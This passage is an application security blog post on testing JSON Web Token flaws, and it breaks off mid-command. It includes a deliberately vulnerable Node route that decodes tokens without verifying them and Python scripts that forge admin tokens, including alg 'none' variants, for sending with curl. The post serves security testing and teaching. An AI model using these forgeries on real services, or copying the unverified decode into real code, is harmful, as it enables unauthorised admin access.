---
title: JWT Vulnerabilities and How to Test Them (2026)
url: https://appsec-labs.com/jwt-vulnerabilities/
source: Application Security Blog
date: 2026-12-17
fetch_date: 2026-12-18T07:27:06.723795
---

# JWT Vulnerabilities and How to Test Them (2026)

[Skip to content](#hv3-main)

[![AppSec Labs](https://appsec-labs.com/wp-content/uploads/2026/08/appsec-logo-2026-ondark.png)](https://appsec-labs.com/)
☰

* [Penetration Testing Services](/our-services/)
  + [Web Applications](/web-application-penetration-testing/)
  + [APIs](/api-penetration-testing/)
  + [AI & LLM](/ai-llm-penetration-testing/)
  + [Mobile Apps](/mobile-application-penetration-testing/)
  + [Cloud](/cloud-penetration-testing/)
  + [SaaS & Multi-Tenant](/saas-penetration-testing/)
  + [Medical](/medical-device-penetration-testing/)
* [CybeRapid](/cyberapid/)
  + [The platform](/cyberapid/)
  + [Inside a test](/cyberapid/inside-a-test/)
  + [Your workspace](/cyberapid/your-workspace/)
  + [Customer login](https://portal.cyberapid.com/)
* Knowledge
  + [Attacks & Tests](/attack-and-tests/)
  + [Coverage matrix](/attack-and-tests/coverage/)
  + [Testing modes](/testing-modes/)
  + [Research](/research/)
  + [Blog](/blog/)
  + [FAQ](/faq/)
* [About](/about/)
  + [Trust & data handling](/trust/)
  + [Testimonials](/testimonials/)
  + [The Book](/managed-code-rootkits/)
  + [Alumni](/alumni/)
* [Careers](/careers/)
* [Pricing](/pricing/)
* [Contact](/contact_us/)
* EN
  + [עברית](/he/)
[Book a call](/book-a-call/)

[Home](https://appsec-labs.com/)
/ [Blog](https://appsec-labs.com/blog/)
/ JWT Vulnerabilities and How to Test Them…

Application Security

# JWT Vulnerabilities and How to Test Them (2026)

How to test JSON Web Tokens: unchecked signatures, alg none, algorithm confusion, weak HMAC secrets, kid / jwk / jku injection and claim checks - with copyable steps, fixes and a CI test.

December 17, 2026
·14 min read

A JWT (JSON Web Token) vulnerability is any way to make a server accept a token it did not issue or should no longer accept: a signature that is never checked, an algorithm the attacker picks, a guessable secret, a key the token itself supplies, or claims nobody validates. The one-line test: change a claim and see whether the API still answers. The one-line fix: verify every token with a pinned algorithm and key, then check its claims.

**Contents**

* [What a JWT vulnerability is](#what-it-is)
* [Where JWT flaws hide](#where-it-hides)
* [How to test a JWT, step by step](#how-to-test)
* [Real issue or false positive?](#real-or-false-positive)
* [How to fix JWT vulnerabilities in four stacks](#how-to-fix)
* [A regression test for CI](#regression-test)
* [Tools](#tools)
* [Mistakes that keep JWT flaws open](#mistakes)
* [Questions](#questions)

## What a JWT vulnerability is

A JWT is three base64url parts joined by dots: a header (the algorithm and, often, a key ID), the claims (who the user is, what they may do, when the token expires) and a signature over the first two. The format is defined in [RFC 7519](https://datatracker.ietf.org/doc/html/rfc7519). The signature is the only thing that stops a holder from rewriting the claims, so every attack below is a way around it. MITRE files the root cause as [CWE-347, improper verification of a cryptographic signature](https://cwe.mitre.org/data/definitions/347.html).

The most common version needs no cryptography at all. Here the code reads the claims and never checks the signature:

```
// GET /api/admin/users  (vulnerable)
app.get("/api/admin/users", async (req, res) => {
  const token = (req.headers.authorization || "").replace(/^Bearer /, "");
  const claims = jwt.decode(token);        // decode() reads the claims, it never checks the signature
  if (!claims || claims.role !== "admin") return res.sendStatus(403);
  res.json(await db.users.list());
});
```

In jsonwebtoken (Node), `jwt.decode()` does not verify anything; `jwt.verify()` does. Other libraries differ: PyJWT's `jwt.decode()` verifies the signature unless you turn that off, so check what your own library's decode call does before you trust it. A decode that skips the check, used on input, lets anyone write `"role": "admin"` into their own token. The other classes are subtler: the verifier runs, but with an algorithm, a key or a set of claims that the attacker controls. The [JWT best current practices (RFC 8725)](https://datatracker.ietf.org/doc/html/rfc8725) list most of them, and the [PortSwigger Web Security Academy](https://portswigger.net/web-security/jwt) has practice labs for each.

For a worked example of a server that trusted a token too far, see [the JWT client-trust admin bypass](https://appsec-labs.com/jwt-client-trust-admin-bypass/).

## Where JWT flaws hide

* **The header**: `alg` (which algorithm to verify with), `kid` (which key), and `jku`, `jwk`, `x5u`, `x5c` (where to get the key). Every one of these is attacker input until the signature has been verified.
* **The claims**: `exp`, `nbf`, `aud`, `iss`, `sub`, and application claims such as `role`, `tenant` or `scope`.
* **The secret or key**: a short HMAC secret, a default from a tutorial, one secret shared by staging and production, or a key committed to the repository or shipped in a mobile app.
* **Second services**: the gateway verifies the token, then an internal service decodes it again and trusts it, or a new microservice copies the claims without checking anything.
* **The lifecycle**: tokens valid for days, logout that only deletes the browser's copy, a role change that the old token still carries, refresh tokens that never rotate.
* **Storage and transport**: tokens in `localStorage`, in URLs (where logs and Referer headers keep them), or in cookies without `HttpOnly` and `Secure`.

If the API also signs whole requests (an HMAC over the body, or a custom signature header), the token is only half of the job: the Hackvertor guides show how to keep re-signing tampered requests in Burp, in [part 1](https://appsec-labs.com/advanced-testing-of-web-application-with-custom-message-signing-using-hackvertor-part-1/) and [part 2](https://appsec-labs.com/a-guide-for-advanced-message-protected-api-hacking-using-hackvertor-and-burp-part-2/).

## How to test a JWT, step by step

You need one valid token per role, a request that needs authentication and returns something user-specific (`/api/me` is ideal), and a way to tell a refusal from success. Work on a test environment where you can, and never paste production tokens into an online decoder.

### 1. Decode the token

Read the header and the claims locally:

```
python3 - "$TOKEN" <<'EOF'
import base64, json, sys
for part in sys.argv[1].split(".")[:2]:
    print(json.dumps(json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))), indent=2))
EOF
```

A typical result:

```
{"alg": "RS256", "typ": "JWT", "kid": "2026-07"}
{"sub": "1042", "role": "user", "aud": "api.example.com",
 "iss": "https://auth.example.com/", "iat": 1797000000, "exp": 1797000900}
```

Note the algorithm, the `kid`, which claims carry authorization (`role` here), and the lifetime: this token lives 900 seconds. An `HS` algorithm means a shared secret you can try to crack; `RS`, `PS` or `ES` means a public key you can try to find.

### 2. Is the signature checked at all?

Build three variants of the token: a changed claim with the old signature, a changed claim with no signature, and `alg` set to `none` in the spellings that naive filters miss:

```
python3 - "$TOKEN" <<'EOF'
import base64, json, sys
def seg(d): return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
head, body, sig = sys.argv[1].split(".")
claims = json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))
claims["role"] = "admin"
print(head + "." + seg(claims) + "." + sig)   # 1. changed claims, the old signature
print(head + "." + seg(claims) + ".")         # 2. changed claims, no signature at all
for alg in ("none", "None", "NONE", "nOnE"):   # 3. alg none, in the spellings filters forget
    print(seg({"alg": alg, "typ": "JWT"}) + "." + seg(claims) + ".")
EOF
```

Save the output to `forged.txt` and send each one:

```
while read -r t; do
  printf '%s  %s\n' "$(curl -s -o /dev/null -w '%{http_c...